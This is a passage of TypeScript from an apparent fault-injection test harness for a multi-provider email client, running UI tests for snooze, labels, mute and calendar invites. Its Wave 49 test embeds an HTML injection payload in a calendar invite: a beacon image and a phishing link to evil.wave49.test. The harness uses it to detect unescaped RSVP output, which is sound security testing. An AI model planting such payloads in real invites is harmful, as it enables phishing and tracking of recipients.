    if (!trio) continue;

    await safeAttack("wave45-ui-spam-lifecycle", mb.accountId, `${mb.providerKind}-actionbar-not-spam-rescue`, async () => {
      const res = await adminFaultJson<{ ok: boolean; error?: string; immediateSqliteLabels?: string[] }>(
        ep.adminUrl,
        "/fault/ui-spam-action",
        {
          accountId: mb.accountId,
          email: mb.email,
          subject: trio.abRescueSubject,
          sourceView: "Spam",
          via: "actionbar",
          action: "not-spam",
        },
      );
      if (!res.ok) throw new Error(`ActionBar Not Spam rescue failed: ${res.error ?? "unknown"}`);
      await adminFault(ep.adminUrl, "/fault/record-ui-spam-action", {
        accountId: mb.accountId,
        via: "actionbar",
        action: "not-spam",
        subject: trio.abRescueSubject,
        expectedFolder: "INBOX",
        immediateSqliteLabels: res.immediateSqliteLabels,
      });
      return `abRescue=${trio.abRescueSubject}, imm=[${(res.immediateSqliteLabels ?? []).join(",")}]`;
    });
  }

  // Restore default active account (gmail-1)
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }

  // Step 6: Final reconciliation sync
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));
}

/**
 * Wave 46: Live UI Quick Steps Execution & Snooze Timestamp Integrity Across All 5 Providers.
 *
 * Seeds a fresh INBOX thread per primary account (gmail-1, imap-1, proton-1, ews-1, graph-1)
 * and a custom Quick Step ("Wave46 Star & Snooze 1h") matching QuickStepEditor's exact schema
 * (`actions: [{ type: "star" }, { type: "snooze", params: { snoozeDuration: 3600000 } }]`),
 * then triggers it via the live right-click thread context menu -> Quick Steps submenu.
 *
 * Verifies that both actions execute and that `threads.snooze_until` is persisted as a valid
 * Unix timestamp in SECONDS (matching `checkSnoozedThreads()` and `getCurrentUnixTimestamp()`),
 * rather than Unix milliseconds (which traps the thread in Snoozed until year ~58,900 AD).
 */
async function runWave46UiQuickStepSnooze(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const primaryAccountIds = new Set(["gmail-1", "imap-1", "proton-1", "ews-1", "graph-1"]);
  const targets = manifest.mailboxes.filter((m) => primaryAccountIds.has(m.accountId));
  const tag = Date.now();
  const snoozeDurationMs = 3_600_000; // 1 hour (matches QuickStepEditor dropdown value)
  const quickStepName = `Wave46 Star & Snooze 1h`;

  const seeded = new Map<string, string>();

  // Step 1: Inject 1 fresh INBOX email per primary account
  for (const mb of targets) {
    const subject = `Wave46QuickStepSnooze-${mb.accountId}-${tag}`;
    await safeAttack("wave46-ui-quick-step-snooze", mb.accountId, `${mb.providerKind}-seed-inbox-target`, async () => {
      const raw = buildMimeMessage({
        from: `QuickStep Sender <qs-${mb.accountId}@wave46.test>`,
        to: [mb.email],
        subject,
        messageId: `<wave46-qs-${mb.accountId}-${tag}@wave46.test>`,
        date: new Date(),
        textBody: `Wave 46 Quick Step snooze integrity probe for ${mb.accountId}.`,
        htmlBody: `<p>Wave 46 Quick Step snooze integrity probe for <b>${mb.accountId}</b>.</p>`,
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      seeded.set(mb.accountId, subject);
      return `seeded=${subject}`;
    });
  }

  // Step 2: Sync so all 5 emails land in INBOX
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));

  // Step 3: Seed Quick Step & execute via live right-click Context Menu -> Quick Steps
  for (const mb of targets) {
    const subject = seeded.get(mb.accountId);
    if (!subject) continue;

    await safeAttack("wave46-ui-quick-step-snooze", mb.accountId, `${mb.providerKind}-run-quick-step`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        error?: string;
        executedAtSec?: number;
        immediateIsSnoozed?: number | null;
        immediateSnoozeUntil?: number | null;
        immediateIsStarred?: number | null;
      }>(ep.adminUrl, "/fault/ui-quick-step", {
        accountId: mb.accountId,
        email: mb.email,
        subject,
        quickStepId: `wave46-qs-${mb.accountId}-${tag}`,
        quickStepName,
        actions: [
          { type: "star" },
          { type: "snooze", params: { snoozeDuration: snoozeDurationMs } },
        ],
      });
      if (!res.ok) throw new Error(`Quick Step execution failed: ${res.error ?? "unknown"}`);

      await adminFault(ep.adminUrl, "/fault/record-ui-quick-step", {
        accountId: mb.accountId,
        quickStepName,
        subject,
        snoozeDurationMs,
        executedAtSec: res.executedAtSec ?? Math.floor(Date.now() / 1000),
        immediateIsSnoozed: res.immediateIsSnoozed,
        immediateSnoozeUntil: res.immediateSnoozeUntil,
        immediateIsStarred: res.immediateIsStarred,
      });

      return `starred=${res.immediateIsStarred}, snoozed=${res.immediateIsSnoozed}, snooze_until=${res.immediateSnoozeUntil}`;
    });
  }

  // Restore default active account (gmail-1)
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }

  // Step 4: Final reconciliation sync
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3500));
}

/**
 * Wave 47: Live UI Label CRUD Lifecycle (Create -> Assign -> Rename -> Sync -> Delete -> Sync)
 * Across All 5 Providers (Gmail, IMAP, Proton, EWS, MS Graph).
 *
 * Targets three real production flaws in `src/stores/labelStore.ts` & `src/services/db/labels.ts`:
 * 1. `useLabelStore.updateLabel` on MS Graph & EWS updates local `labels.name` for category labels
 *    without updating server categories, so the next routine delta sync overwrites `labels.name`
 *    back to the original category name.
 * 2. `dbDeleteLabel` (`src/services/db/labels.ts`) only deletes from `labels` without cleaning up
 *    `thread_labels`, leaving orphaned `thread_labels` rows across all 5 providers.
 * 3. `useLabelStore.deleteLabel` on MS Graph & EWS skips server-side category removal, so the next
 *    routine delta sync resurrects the deleted label in both `labels` and `thread_labels`.
 */
async function runWave47UiLabelLifecycle(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const primaryAccountIds = new Set(["gmail-1", "imap-1", "proton-1", "ews-1", "graph-1"]);
  const targets = manifest.mailboxes.filter((m) => primaryAccountIds.has(m.accountId));
  const tag = Date.now();

  const mutateStarOnServer = async (mb: MailboxSpec, subject: string, starred: boolean): Promise<string> => {
    if (mb.providerKind === "gmail") {
      const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
      const listRes = (await (
        await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages?q=${encodeURIComponent(subject)}`, {
          headers: auth,
        })
      ).json()) as { messages?: Array<{ id: string }> };
      const ids = (listRes.messages ?? []).map((m) => m.id);
      for (const id of ids) {
        await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${id}/modify`, {
          method: "POST",
          headers: auth,
          body: JSON.stringify(starred ? { addLabelIds: ["STARRED"] } : { removeLabelIds: ["STARRED"] }),
        });
      }
      return `gmail-${starred ? "starred" : "unstarred"}=${ids.length}`;
    }
    if (mb.providerKind === "msgraph") {
      const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
      const listRes = (await (
        await fetch(`${ep.graphUrl}/v1.0/me/messages?$top=100`, { headers: auth })
      ).json()) as { value?: Array<{ id: string; subject?: string }> };
      const matching = (listRes.value ?? []).filter((m) => (m.subject ?? "").trim() === subject);
      for (const m of matching) {
        await fetch(`${ep.graphUrl}/v1.0/me/messages/${m.id}`, {
          method: "PATCH",
          headers: auth,
          body: JSON.stringify({ flag: { flagStatus: starred ? "flagged" : "notFlagged" } }),
        });
      }
      return `graph-${starred ? "flagged" : "unflagged"}=${matching.length}`;
    }
    if (mb.providerKind === "ews") {
      const soap = async (body: string) =>
        fetch(ep.ewsUrl, {
          method: "POST",
          headers: {
            "Content-Type": "text/xml; charset=utf-8",
            Authorization: `Bearer ${mb.secret}`,
            "X-AnchorMailbox": mb.email,
          },
          body: `<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:m="http://schemas.microsoft.com/exchange/services/2006/messages" xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types"><soap:Body>${body}</soap:Body></soap:Envelope>`,
        });
      const findXml = await (
        await soap(
          `<m:FindItem Traversal="Shallow"><m:ItemShape><t:BaseShape>Default</t:BaseShape></m:ItemShape><m:ParentFolderIds><t:DistinguishedFolderId Id="inbox"/></m:ParentFolderIds></m:FindItem>`,
        )
      ).text();
      const itemIds: string[] = [];
      const msgRegex = /<t:Message>[\s\S]*?<\/t:Message>/g;
      for (const match of findXml.matchAll(msgRegex)) {
        const block = match[0];
        if (!block.includes(`<t:Subject>${subject}</t:Subject>`)) continue;
        const idMatch = block.match(/<t:ItemId Id="([^"]+)"/);
        if (idMatch?.[1]) itemIds.push(idMatch[1]);
      }
      const flagStatus = starred ? "Flagged" : "NotFlagged";
      for (const id of itemIds) {
        await soap(
          `<m:UpdateItem ConflictResolution="AlwaysOverwrite"><m:ItemChanges><t:ItemChange><t:ItemId Id="${id}"/><t:Updates><t:SetItemField><t:FieldURI FieldURI="item:Flag"/><t:Message><t:Flag><t:FlagStatus>${flagStatus}</t:FlagStatus></t:Flag></t:Message></t:SetItemField></t:Updates></t:ItemChange></m:ItemChanges></m:UpdateItem>`,
        );
      }
      return `ews-${starred ? "flagged" : "unflagged"}=${itemIds.length}`;
    }
    const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
    const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;
    const searchRes = await runImapScript(host, port, mb.email, mb.secret, [
      `SELECT "INBOX"`,
      `UID SEARCH SUBJECT "${subject}"`,
    ]);
    const searchReply = searchRes[2] ?? "";
    const match = searchReply.match(/^\* SEARCH\s+([0-9 ]+)$/m);
    const uids = match?.[1]
      ? match[1]
          .trim()
          .split(/\s+/)
          .filter((u) => /^\d+$/.test(u))
      : [];
    if (uids.length > 0) {
      const op = starred ? "+FLAGS" : "-FLAGS";
      await runImapScript(host, port, mb.email, mb.secret, [
        `SELECT "INBOX"`,
        `UID STORE ${uids.join(",")} ${op} (\\Flagged)`,
      ]);
    }
    return `${mb.providerKind}-${starred ? "flagged" : "unflagged"}=${uids.length}`;
  };

  interface Wave47Plan {
    mb: MailboxSpec;
    subject: string;
    originalName: string;
    renamedName: string;
    labelId?: string;
  }
  const plans: Wave47Plan[] = [];

  // Step 1: Seed 1 fresh INBOX email per primary account
  for (const mb of targets) {
    const subject = `Wave47LabelLifecycle-${mb.accountId}-${tag}`;
    const originalName = `W47Orig-${mb.providerKind}-${tag % 10000}`;
    const renamedName = `W47Ren-${mb.providerKind}-${tag % 10000}`;
    plans.push({ mb, subject, originalName, renamedName });

    await safeAttack("wave47-ui-label-lifecycle", mb.accountId, `${mb.providerKind}-seed-inbox-target`, async () => {
      const raw = buildMimeMessage({
        from: `Label Lifecycle <w47-${mb.accountId}@wave47.test>`,
        to: [mb.email],
        subject,
        messageId: `<wave47-label-${mb.accountId}-${tag}@wave47.test>`,
        date: new Date(),
        textBody: `Wave 47 live UI label CRUD lifecycle probe for ${mb.accountId}.`,
        htmlBody: `<p>Wave 47 live UI label CRUD lifecycle probe for <b>${mb.accountId}</b>.</p>`,
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      return `seeded=${subject}`;
    });
  }

  // Step 2: Sync so all 5 emails land in INBOX
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));

  // Step 3 (Phase A): Create label -> Assign to thread -> Rename label via live UI
  for (const plan of plans) {
    await safeAttack("wave47-ui-label-lifecycle", plan.mb.accountId, `${plan.mb.providerKind}-ui-create-assign-rename`, async () => {
      const res = await adminFaultJson<{ ok: boolean; error?: string; labelId?: string; threadId?: string }>(
        ep.adminUrl,
        "/fault/ui-label-create-assign-rename",
        {
          accountId: plan.mb.accountId,
          email: plan.mb.email,
          subject: plan.subject,
          originalName: plan.originalName,
          renamedName: plan.renamedName,
        },
      );
      if (!res.ok || !res.labelId) {
        throw new Error(`UI label create/assign/rename failed: ${res.error ?? "unknown"}`);
      }
      plan.labelId = res.labelId;
      return `labelId=${res.labelId}, renamed=${plan.originalName}->${plan.renamedName}`;
    });
  }

  // Step 4 (Phase B): Routine server-side flag mutation (star) + sync to test rename persistence
  await Promise.all(
    plans
      .filter((p) => p.labelId)
      .map((plan) =>
        safeAttack("wave47-ui-label-lifecycle", plan.mb.accountId, `${plan.mb.providerKind}-server-star-after-rename`, () =>
          mutateStarOnServer(plan.mb, plan.subject, true),
        ),
      ),
  );
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));

  // Step 5 (Phase C): Snapshot post-rename-sync name & delete label via Sidebar context menu
  for (const plan of plans) {
    if (!plan.labelId) continue;
    await safeAttack("wave47-ui-label-lifecycle", plan.mb.accountId, `${plan.mb.providerKind}-ui-delete-label`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        error?: string;
        nameAfterRenameSync?: string | null;
        immediateThreadHasDeletedLabel?: boolean;
      }>(ep.adminUrl, "/fault/ui-label-delete", {
        accountId: plan.mb.accountId,
        email: plan.mb.email,
        labelId: plan.labelId,
        originalName: plan.originalName,
        renamedName: plan.renamedName,
      });
      if (!res.ok) {
        throw new Error(`UI label delete failed: ${res.error ?? "unknown"}`);
      }
      await adminFault(ep.adminUrl, "/fault/record-ui-label-lifecycle", {
        accountId: plan.mb.accountId,
        subject: plan.subject,
        originalName: plan.originalName,
        renamedName: plan.renamedName,
        labelId: plan.labelId,
        nameAfterRenameSync: res.nameAfterRenameSync ?? null,
        immediateThreadHasDeletedLabel: Boolean(res.immediateThreadHasDeletedLabel),
      });
      return `nameAfterRenameSync=${res.nameAfterRenameSync ?? "null"}, immediateOrphan=${res.immediateThreadHasDeletedLabel}`;
    });
  }

  // Step 6 (Phase D): Routine server-side flag mutation (unstar) + final sync to test deletion non-resurrection
  await Promise.all(
    plans
      .filter((p) => p.labelId)
      .map((plan) =>
        safeAttack("wave47-ui-label-lifecycle", plan.mb.accountId, `${plan.mb.providerKind}-server-unstar-after-delete`, () =>
          mutateStarOnServer(plan.mb, plan.subject, false),
        ),
      ),
  );

  // Restore default active account (gmail-1)
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));
}

/**
 * Wave 48: Live UI Mute Thread & New-Reply Auto-Archive Persistence Across All 5 Providers
 *
 * Targets a real cross-provider gap between `ActionBar.tsx` / `ContextMenuPortal.tsx` /
 * `useKeyboardShortcuts.ts` (which expose Mute on all 5 providers via `muteThreadDb` +
 * `archiveThread`) and the 4 non-Gmail sync engines (`src/services/imap/sync.ts`,
 * `src/services/microsoft/graphSync.ts`, `src/services/microsoft/ewsSync.ts`), which
 * never check `getMutedThreadIds()` on incoming replies (unlike `src/services/gmail/sync.ts:888-901`).
 *
 * Lifecycle per primary account (gmail-1, imap-1, proton-1, ews-1, graph-1):
 *   1. Deliver a root message into INBOX and sync.
 *   2. Open the thread in the live Electron UI and click ActionBar `button[aria-label="Mute"]`.
 *   3. Sync so the archive mutation settles on server + SQLite.
 *   4. Deliver a new reply into the SAME thread (matching Gmail threadId / EWS & Graph
 *      conversationId / IMAP & Proton In-Reply-To + References) in INBOX and sync twice.
 *   5. Oracle verifies the muted thread retained `is_muted = 1`, ingested the reply into
 *      the same thread, and stayed out of INBOX in both SQLite (`thread_labels`) and on the server.
 */
async function runWave48UiMuteThreadPersistence(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const primaryAccountIds = new Set(["gmail-1", "imap-1", "proton-1", "ews-1", "graph-1"]);
  const targets = manifest.mailboxes.filter((m) => primaryAccountIds.has(m.accountId));
  const tag = Date.now();

  interface MutePlan {
    mb: ChaosManifest["mailboxes"][number];
    rootSubject: string;
    replySubject: string;
    rootMessageId: string;
    replyMessageId: string;
    serverThreadId: string;
    sqliteThreadId?: string;
    immediateIsMuted?: number | null;
    immediateLabels?: string[];
  }
  const plans: MutePlan[] = [];

  // Phase 1: Deliver a fresh root message into INBOX for each primary account
  for (const mb of targets) {
    const rootSubject = `Wave48Mute-${mb.accountId}-${tag}`;
    const replySubject = `Re: ${rootSubject}`;
    const rootMessageId = `<wave48-root-${mb.accountId}-${tag}@wave48.test>`;
    const replyMessageId = `<wave48-reply1-${mb.accountId}-${tag}@wave48.test>`;

    await safeAttack("wave48-ui-mute-persistence", mb.accountId, `${mb.providerKind}-seed-root`, async () => {
      const res = await adminFaultJson<{ ok: boolean; id: string; threadId: string }>(
        ep.adminUrl,
        "/fault/deliver-cross-delta-msg",
        {
          providerKind: mb.providerKind,
          email: mb.email,
          from: `Noisy Threader <noisy-${mb.accountId}@wave48.test>`,
          subject: rootSubject,
          messageId: rootMessageId,
          textBody: `Wave 48 mute persistence root message for ${mb.accountId}.`,
          dateOffsetSec: -30,
        },
      );
      if (!res.ok) throw new Error(`Failed to deliver root message for ${mb.accountId}`);
      plans.push({
        mb,
        rootSubject,
        replySubject,
        rootMessageId,
        replyMessageId,
        serverThreadId: res.threadId ?? "",
      });
      return `root=${rootSubject}, srvTid=${res.threadId ?? ""}`;
    });
  }

  // Sync so SuiteMail ingests all 5 root threads into INBOX
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));

  // Phase 2: Open each thread in the live Electron UI and click ActionBar "Mute"
  for (const plan of plans) {
    await safeAttack("wave48-ui-mute-persistence", plan.mb.accountId, `${plan.mb.providerKind}-ui-mute-actionbar`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        error?: string;
        threadId?: string;
        immediateIsMuted?: number | null;
        immediateLabels?: string[];
      }>(ep.adminUrl, "/fault/ui-mute-thread", {
        accountId: plan.mb.accountId,
        email: plan.mb.email,
        subject: plan.rootSubject,
      });
      if (!res.ok || !res.threadId) {
        throw new Error(`UI Mute failed: ${res.error ?? "missing threadId"}`);
      }
      plan.sqliteThreadId = res.threadId;
      plan.immediateIsMuted = res.immediateIsMuted ?? null;
      plan.immediateLabels = res.immediateLabels ?? [];
      return `tid=${res.threadId}, isMuted=${res.immediateIsMuted}, immLabels=[${(res.immediateLabels ?? []).join(",")}]`;
    });
  }

  // Settle archive mutations on all 5 servers before delivering replies
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3500));

  // Phase 3: Deliver a new reply into each muted thread in INBOX
  for (const plan of plans) {
    if (!plan.sqliteThreadId) continue;
    await safeAttack("wave48-ui-mute-persistence", plan.mb.accountId, `${plan.mb.providerKind}-deliver-muted-reply`, async () => {
      const res = await adminFaultJson<{ ok: boolean; id: string; threadId: string }>(
        ep.adminUrl,
        "/fault/deliver-cross-delta-msg",
        {
          providerKind: plan.mb.providerKind,
          email: plan.mb.email,
          from: `Noisy Replier <replier-${plan.mb.accountId}@wave48.test>`,
          subject: plan.replySubject,
          messageId: plan.replyMessageId,
          inReplyTo: plan.rootMessageId,
          references: [plan.rootMessageId],
          threadId: plan.mb.providerKind === "gmail" ? plan.serverThreadId : undefined,
          conversationId:
            plan.mb.providerKind === "ews" || plan.mb.providerKind === "msgraph"
              ? plan.serverThreadId
              : undefined,
          textBody: `Wave 48 noisy reply while muted for ${plan.mb.accountId} — must be auto-archived.`,
          dateOffsetSec: 5,
        },
      );
      if (!res.ok) throw new Error(`Failed to deliver reply for ${plan.mb.accountId}`);

      await adminFault(ep.adminUrl, "/fault/record-ui-mute", {
        accountId: plan.mb.accountId,
        rootSubject: plan.rootSubject,
        replySubject: plan.replySubject,
        threadId: plan.sqliteThreadId,
        immediateIsMuted: plan.immediateIsMuted ?? null,
        immediateLabels: plan.immediateLabels ?? [],
      });
      return `reply=${plan.replySubject}, srvTid=${res.threadId ?? ""}`;
    });
  }

  // Restore default active account (gmail-1)
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }

  // Phase 4: Sync twice — first sync ingests the reply (and triggers auto-archive if implemented),
  // second sync reconciles any server-side archive mutation back to SQLite.
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3500));
}

/**
 * Wave 49: Live UI Calendar Invite Detection & RSVP Security + Protocol Fidelity Across All 5 Providers
 *
 * Targets `src/services/calendar/inviteDetector.ts`, `src/components/email/CalendarInviteBanner.tsx`,
 * and `src/components/email/MessageItem.tsx`:
 *   - 49A (Security + Protocol): Deliver an inline iCalendar invite whose `SUMMARY:` contains raw HTML
 *     (`<img src="http://127.0.0.1:9999/rsvp-beacon-..."> <a href="https://evil.wave49.test/phish">Click</a>`)
 *     and a valid RFC 5322 `Message-ID`. Open the thread in the live UI and click "Yes, Accept".
 *     Oracle inspects the actual outgoing RSVP email captured on each of the 5 servers:
 *       1. Outgoing HTML/beacon injection: `respondToInvite()` interpolates `invite.summary` unescaped
 *          into `htmlBody` (`<em>${invite.summary}</em>`), sending attacker HTML/beacons from the victim's account.
 *       2. Malformed `In-Reply-To`: `respondToInvite()` sets `inReplyTo: message.id` (local provider DB ID)
 *          instead of `message.message_id_header`.
 *   - 49B (Standard RFC 6047 `.ics` attachment detection): Deliver a standard `multipart/mixed` email
 *     with a plain-text body and a `text/calendar` `invite.ics` attachment (how Google Calendar / Outlook /
 *     Apple Calendar send invites). Open the thread in the live UI and verify whether `CalendarInviteBanner`
 *     renders. (`detectInviteFromMessage()` checks `hasIcsAttachment(attachments)` and then re-runs
 *     `extractRawICal(message.body_text)` instead of reading the `.ics` attachment!)
 */
async function runWave49UiCalendarInviteRsvpSecurity(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const primaryAccountIds = new Set(["gmail-1", "imap-1", "proton-1", "ews-1", "graph-1"]);
  const targets = manifest.mailboxes.filter((m) => primaryAccountIds.has(m.accountId));
  const tag = Date.now();

  interface CalPlan {
    mb: ChaosManifest["mailboxes"][number];
    inlineSubject: string;
    inlineMessageId: string;
    inlineUid: string;
    organizerEmail: string;
    injectedHtmlMarker: string;
    icsAttSubject: string;
    inlineBannerVisible: boolean;
    inlineRsvpClicked: boolean;
    inlineUiStatusText?: string;
    icsAttBannerVisible: boolean;
    icsAttRowCount: number;
  }
  const plans: CalPlan[] = [];

  // Phase 1: Inject both 49A (inline invite with HTML/beacon payload in SUMMARY) and
  // 49B (standard RFC 6047 multipart/mixed email with text/calendar invite.ics attachment)
  for (const mb of targets) {
    const inlineSubject = `Wave49CalInline-${mb.accountId}-${tag}`;
    const inlineMessageId = `<wave49-invite-${mb.accountId}-${tag}@wave49.test>`;
    const inlineUid = `wave49-rsvp-${mb.accountId}-${tag}@wave49.test`;
    const organizerEmail = `organizer-${mb.accountId}-${tag}@wave49.test`;
    const injectedHtmlMarker = `<img src="http://127.0.0.1:9999/rsvp-beacon-${mb.accountId}-${tag}">`;
    const icsAttSubject = `Wave49CalAttach-${mb.accountId}-${tag}`;

    const plan: CalPlan = {
      mb,
      inlineSubject,
      inlineMessageId,
      inlineUid,
      organizerEmail,
      injectedHtmlMarker,
      icsAttSubject,
      inlineBannerVisible: false,
      inlineRsvpClicked: false,
      icsAttBannerVisible: false,
      icsAttRowCount: 0,
    };
    plans.push(plan);

    const inlineIcs = [
      "BEGIN:VCALENDAR",
      "VERSION:2.0",
      "PRODID:-//Wave49//Chaos//EN",
      "METHOD:REQUEST",
      "BEGIN:VEVENT",
      `UID:${inlineUid}`,
      "DTSTAMP:20261212T220000Z",
      "DTSTART:20261220T150000Z",
      "DTEND:20261220T160000Z",
      `SUMMARY:Q4 Review ${injectedHtmlMarker} <a href="https://evil.wave49.test/phish">Click</a>`,
      `ORGANIZER;CN=Wave49 Organizer:mailto:${organizerEmail}`,
      `ATTENDEE;PARTSTAT=NEEDS-ACTION:mailto:${mb.email}`,
      "LOCATION:Room 49",
      "END:VEVENT",
      "END:VCALENDAR",
    ].join("\r\n");

    await safeAttack("wave49-calendar-rsvp-security", mb.accountId, `${mb.providerKind}-inject-inline-invite`, async () => {
      const raw = buildMimeMessage({
        from: `Wave49 Organizer <${organizerEmail}>`,
        to: [mb.email],
        subject: inlineSubject,
        date: new Date(Date.now() - 20_000),
        messageId: inlineMessageId,
        textBody: inlineIcs,
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      return `inline=${inlineSubject}, uid=${inlineUid}`;
    });

    const attachedIcs = [
      "BEGIN:VCALENDAR",
      "VERSION:2.0",
      "PRODID:-//Wave49//Chaos//EN",
      "METHOD:REQUEST",
      "BEGIN:VEVENT",
      `UID:wave49-icsatt-${mb.accountId}-${tag}@wave49.test`,
      "DTSTAMP:20261212T220000Z",
      "DTSTART:20261221T170000Z",
      "DTEND:20261221T180000Z",
      `SUMMARY:Wave49 Attached ICS Review ${mb.accountId}`,
      `ORGANIZER;CN=Wave49 Att Organizer:mailto:att-org-${mb.accountId}-${tag}@wave49.test`,
      `ATTENDEE;PARTSTAT=NEEDS-ACTION:mailto:${mb.email}`,
      "LOCATION:Conference Room B",
      "END:VEVENT",
      "END:VCALENDAR",
    ].join("\r\n");

    await safeAttack("wave49-calendar-rsvp-security", mb.accountId, `${mb.providerKind}-inject-ics-attachment`, async () => {
      const raw = buildMimeMessage({
        from: `Wave49 Att Organizer <att-org-${mb.accountId}-${tag}@wave49.test>`,
        to: [mb.email],
        subject: icsAttSubject,
        date: new Date(Date.now() - 10_000),
        messageId: `<wave49-icsatt-${mb.accountId}-${tag}@wave49.test>`,
        textBody: "You are invited to the Q4 Architecture Review. Please open the attached invite.ics to RSVP.",
        attachments: [
          {
            filename: "invite.ics",
            contentType: "text/calendar",
            content: Buffer.from(attachedIcs, "utf8"),
            isInline: false,
          },
        ],
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      return `icsAtt=${icsAttSubject}`;
    });
  }

  // Sync so SuiteMail ingests all 10 messages + attachment metadata into SQLite
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));

  // Phase 2: Drive the live Electron UI for both 49A (click "Yes, Accept") and 49B (check .ics banner)
  for (const plan of plans) {
    await safeAttack("wave49-calendar-rsvp-security", plan.mb.accountId, `${plan.mb.providerKind}-ui-rsvp-accept`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        error?: string;
        threadId?: string;
        bannerVisible: boolean;
        rsvpClicked: boolean;
        statusText?: string;
      }>(ep.adminUrl, "/fault/ui-calendar-invite-rsvp", {
        accountId: plan.mb.accountId,
        email: plan.mb.email,
        subject: plan.inlineSubject,
      });
      if (!res.ok) throw new Error(`UI RSVP driver failed: ${res.error ?? "unknown"}`);
      plan.inlineBannerVisible = res.bannerVisible;
      plan.inlineRsvpClicked = res.rsvpClicked;
      plan.inlineUiStatusText = res.statusText;
      return `banner=${res.bannerVisible}, clicked=${res.rsvpClicked}, status=${res.statusText ?? "none"}`;
    });

    await safeAttack("wave49-calendar-rsvp-security", plan.mb.accountId, `${plan.mb.providerKind}-ui-check-ics-att`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        error?: string;
        threadId?: string;
        bannerVisible: boolean;
        attachmentCount: number;
      }>(ep.adminUrl, "/fault/ui-check-ics-banner", {
        accountId: plan.mb.accountId,
        email: plan.mb.email,
        subject: plan.icsAttSubject,
      });
      if (!res.ok) throw new Error(`UI ICS attachment check failed: ${res.error ?? "unknown"}`);
      plan.icsAttBannerVisible = res.bannerVisible;
      plan.icsAttRowCount = res.attachmentCount;
      return `attRows=${res.attachmentCount}, banner=${res.bannerVisible}`;
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-calendar-invite", {
      accountId: plan.mb.accountId,
      inlineSubject: plan.inlineSubject,
      inlineMessageId: plan.inlineMessageId,
      inlineUid: plan.inlineUid,
      organizerEmail: plan.organizerEmail,
      injectedHtmlMarker: plan.injectedHtmlMarker,
      inlineBannerVisible: plan.inlineBannerVisible,
      inlineRsvpClicked: plan.inlineRsvpClicked,
      inlineUiStatusText: plan.inlineUiStatusText,
      icsAttSubject: plan.icsAttSubject,
      icsAttBannerVisible: plan.icsAttBannerVisible,
      icsAttRowCount: plan.icsAttRowCount,
    });
  }

  // Restore default active account (gmail-1)
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }

  // Settle sync so Sent items reconcile
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));
}

/**
 * Wave 50: Live UI Reply-All with Quoted Comma Display Names ("Last, First") Across All 5 Providers
 *
 * Targets `crates/supermail-core/src/imap/client.rs` (`format_address_list`),
 * `src/services/microsoft/graphModel.ts` (`formatGraphAddress`),
